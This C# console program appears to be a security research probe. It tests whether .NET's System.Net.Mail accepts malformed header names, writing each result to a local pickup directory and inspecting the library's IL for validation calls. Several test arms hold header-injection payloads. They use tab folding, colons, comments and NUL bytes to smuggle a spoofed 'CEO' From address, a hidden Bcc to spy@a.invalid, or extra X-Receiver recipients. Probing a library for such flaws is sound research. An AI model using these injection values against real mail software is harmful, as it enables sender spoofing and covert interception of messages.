using System.Diagnostics;
using System.Net.Mail;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;

namespace E42Q39;

internal static class Program
{
    private static readonly string[] s_arms =
    {
        "baseline",
        "from_colon_space",
        "from_trailing_space",
        "from_colon_mailbox",
        "fold_from_comment",
        "bcc_colon_mailbox",
        "xreceiver_colon",
        "exact_xreceiver",
        "fold_xreceiver_comment",
        "fold_xreceiver_comment_space",
        "fold_xreceiver_nul",
        "fold_xreceiver_plain",
        "fold_xreceiver_simple",
        "add_fold_control"
    };

    private static int Main(string[] args)
    {
        try
        {
            if (args.Length == 0)
            {
                Console.WriteLine("usage: E42Q39Probe env | arms | emit <arm> <outDir> <domain> <marker>");
                return 2;
            }

            switch (args[0])
            {
                case "env":
                    PrintEnv();
                    return 0;
                case "arms":
                    foreach (string arm in s_arms)
                    {
                        Console.WriteLine(arm);
                    }
                    return 0;
                case "emit":
                    return Emit(args);
                default:
                    Console.WriteLine("unknown command");
                    return 2;
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine("FATAL=" + ex.GetType().FullName + ":" + EscapeText(ex.Message));
            Console.WriteLine(ex.StackTrace);
            return 1;
        }
    }

    private static int Emit(string[] args)
    {
        if (args.Length != 5)
        {
            Console.WriteLine("usage: emit <arm> <outDir> <domain> <marker>");
            return 2;
        }

        string arm = args[1];
        string outDir = args[2];
        string domain = args[3];
        string marker = args[4];

        if (!s_arms.Contains(arm, StringComparer.Ordinal))
        {
            Console.WriteLine("UNKNOWN_ARM=" + arm);
            return 2;
        }

        Directory.CreateDirectory(outDir);

        MailMessage message = new MailMessage();
        message.From = new MailAddress("sender@" + domain);
        message.To.Add("victim@" + domain);
        message.Subject = "E42Q39 " + arm + " " + marker;
        message.Body = "E42Q39-BODY-MARKER=" + marker + "\r\nE42Q39-ARM=" + arm + "\r\n";

        try
        {
            ConfigureArm(message, arm, domain);
        }
        catch (Exception ex)
        {
            bool expected = arm == "add_fold_control" && ex is FormatException;
            Console.WriteLine("ARM=" + arm);
            Console.WriteLine("MARKER=" + marker);
            Console.WriteLine("CONFIGURE_EXCEPTION=" + ex.GetType().FullName + ":" + EscapeText(ex.Message));
            Console.WriteLine("STATUS=" + (expected ? "EXPECTED_EXCEPTION" : "CONFIGURE_EXCEPTION"));
            message.Dispose();
            return expected ? 0 : 3;
        }

        try
        {
            using SmtpClient client = new SmtpClient
            {
                Host = "127.0.0.1",
                Port = 25,
                DeliveryMethod = SmtpDeliveryMethod.SpecifiedPickupDirectory,
                PickupDirectoryLocation = outDir,
                EnableSsl = false,
            };
            client.Send(message);
        }
        catch (Exception ex)
        {
            Console.WriteLine("ARM=" + arm);
            Console.WriteLine("MARKER=" + marker);
            Console.WriteLine("SEND_EXCEPTION=" + ex.GetType().FullName + ":" + EscapeText(ex.Message));
            Console.WriteLine("STATUS=SEND_EXCEPTION");
            message.Dispose();
            return 4;
        }
        finally
        {
            message.Dispose();
        }

        string[] files = Directory.GetFiles(outDir, "*.eml");
        Console.WriteLine("ARM=" + arm);
        Console.WriteLine("MARKER=" + marker);
        Console.WriteLine("STATUS=OK");
        Console.WriteLine("OUT_DIR=" + outDir);
        Console.WriteLine("FILES=" + files.Length);

        foreach (string file in files)
        {
            byte[] bytes = File.ReadAllBytes(file);
            Console.WriteLine("FILE=" + Path.GetFileName(file));
            Console.WriteLine("FILE_LEN=" + bytes.Length);
            Console.WriteLine("FILE_SHA256=" + Hash(bytes));
            Console.WriteLine("RAW_ESCAPED=" + Escape(bytes));
        }

        return 0;
    }

    private static void ConfigureArm(MailMessage message, string arm, string domain)
    {
        switch (arm)
        {
            case "baseline":
                break;

            case "from_colon_space":
                message.Headers["From: "] = "\"Display\" <spoof@a.invalid>";
                break;

            case "from_trailing_space":
                message.Headers["From "] = "spoof@a.invalid";
                break;

            case "from_colon_mailbox":
                message.Headers["From: \"CEO\" <spoof@a.invalid> (x"] = "x)";
                break;

            case "fold_from_comment":
                message.Headers["From"] = "placeholder@a.invalid";
                message.Headers["\t,spoof@a.invalid (x"] = "x)";
                break;

            case "bcc_colon_mailbox":
                message.Headers["Bcc: spy@a.invalid (x"] = "x)";
                break;

            case "xreceiver_colon":
                message.Headers["X-Receiver: observer@" + domain + " (x"] = "x)";
                break;

            case "exact_xreceiver":
                message.Headers["X-Receiver"] = "observer@" + domain;
                break;

            case "fold_xreceiver_comment":
                message.Headers["\t,observer@" + domain + " (x"] = "x)";
                break;

            case "fold_xreceiver_comment_space":
                message.Headers[" ,observer@" + domain + " (x"] = "x)";
                break;

            case "fold_xreceiver_nul":
                message.Headers["\t,observer@" + domain + "\0"] = "x";
                break;

            case "fold_xreceiver_plain":
                message.Headers["\t,observer@" + domain] = "x";
                break;

            case "fold_xreceiver_simple":
                message.Headers["\tX-Test"] = "v";
                break;

            case "add_fold_control":
                message.Headers.Add("\t,observer@" + domain + " (x", "x)");
                break;

            default:
                throw new ArgumentException("unknown arm: " + arm);
        }
    }

    private static void PrintEnv()
    {
        Console.WriteLine("=== ENV ===");
        Console.WriteLine("FRAMEWORK=" + RuntimeInformation.FrameworkDescription);
        Console.WriteLine("RUNTIME_VERSION=" + Environment.Version);
        Console.WriteLine("OS=" + RuntimeInformation.OSDescription);
        Console.WriteLine("ARCH=" + RuntimeInformation.ProcessArchitecture);

        Assembly assembly = typeof(MailMessage).Assembly;
        string location = assembly.Location;
        FileVersionInfo fvi = FileVersionInfo.GetVersionInfo(location);
        Console.WriteLine("MAIL_ASSEMBLY=" + assembly.FullName);
        Console.WriteLine("MAIL_ASSEMBLY_LOCATION=" + location);
        Console.WriteLine("MAIL_ASSEMBLY_FILE_VERSION=" + (fvi.FileVersion ?? "?"));
        Console.WriteLine("MAIL_ASSEMBLY_PRODUCT_VERSION=" + (fvi.ProductVersion ?? "?"));
        Console.WriteLine("MAIL_ASSEMBLY_SHA256=" + Hash(File.ReadAllBytes(location)));

        Type? headerCollection = assembly.GetType("System.Net.Mime.HeaderCollection", throwOnError: false);
        Console.WriteLine("HEADERCOLLECTION_TYPE=" + (headerCollection?.FullName ?? "missing"));
        if (headerCollection is not null)
        {
            foreach (string methodName in new[] { "Set", "Add" })
            {
                MethodInfo? method = headerCollection.GetMethod(
                    methodName,
                    BindingFlags.Public | BindingFlags.Instance,
                    binder: null,
                    types: new[] { typeof(string), typeof(string) },
                    modifiers: null);

                if (method is null)
                {
                    Console.WriteLine("HEADERCOLLECTION_" + methodName + "_METHOD=missing");
                    continue;
                }

                byte[] il = method.GetMethodBody()?.GetILAsByteArray() ?? Array.Empty<byte>();
                Console.WriteLine("HEADERCOLLECTION_" + methodName + "_IL_LEN=" + il.Length);
                Console.WriteLine("HEADERCOLLECTION_" + methodName + "_IL_SHA256=" + Hash(il));
                Console.WriteLine("HEADERCOLLECTION_" + methodName + "_CALLS_ISASCII=" +
                    ContainsCall(il, assembly, "System.Net.Mime.MimeBasePart", "IsAscii"));
                Console.WriteLine("HEADERCOLLECTION_" + methodName + "_CALLS_VALIDATEHEADERNAME=" +
                    ContainsCall(il, assembly, "System.Net.Mail.MailBnfHelper", "ValidateHeaderName"));
            }
        }

        Console.WriteLine("=== END ENV ===");
    }

    private static bool ContainsCall(byte[] il, Assembly assembly, string typeName, string methodName)
    {
        Type? type = assembly.GetType(typeName);
        if (type is null)
        {
            return false;
        }

        HashSet<int> tokens = new HashSet<int>(
            type.GetMethods(BindingFlags.Static | BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic)
                .Where(method => method.Name == methodName)
                .Select(method => method.MetadataToken));

        if (tokens.Count == 0)
        {
            return false;
        }

        for (int i = 0; i + 4 < il.Length; i++)
        {
            if ((il[i] == 0x28 || il[i] == 0x6F) && tokens.Contains(BitConverter.ToInt32(il, i + 1)))
            {
                return true;
            }
        }

        return false;
    }

    private static string Hash(byte[] bytes)
    {
        return Convert.ToHexString(SHA256.HashData(bytes)).ToLowerInvariant();
    }

    private static string EscapeText(string text)
    {
        return text.Replace("\r", "\\r").Replace("\n", "\\n");
    }

    private static string Escape(byte[] bytes)
    {
        StringBuilder builder = new StringBuilder();
        foreach (byte value in bytes)
        {
            switch (value)
            {
                case (byte)'\r':
                    builder.Append("\\r");
                    break;
                case (byte)'\n':
                    builder.Append("\\n");
                    break;
                case (byte)'\t':
                    builder.Append("\\t");
                    break;
                case (byte)'\\':
                    builder.Append("\\\\");
                    break;
                default:
                    if (value >= 0x20 && value < 0x7f)
                    {
                        builder.Append((char)value);
                    }
                    else
                    {
                        builder.Append("\\x");
                        builder.Append(value.ToString("X2"));
                    }
                    break;
            }
        }

        return builder.ToString();
    }
}
